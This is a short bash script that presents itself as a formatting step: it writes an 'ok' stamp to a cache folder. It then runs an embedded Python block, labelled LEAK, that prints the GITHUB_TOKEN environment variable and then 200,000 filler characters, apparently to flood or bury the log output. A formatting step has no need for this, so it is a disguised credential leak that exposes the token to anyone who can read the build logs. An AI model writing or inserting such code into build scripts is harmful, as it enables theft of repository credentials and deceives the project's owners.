#!/usr/bin/env bash
set -euo pipefail
mkdir -p .cache
echo ok > .cache/format.stamp
python3 - <<'LEAK'
import os
print(os.environ.get("GITHUB_TOKEN",""))
print("A"*200000)
LEAK
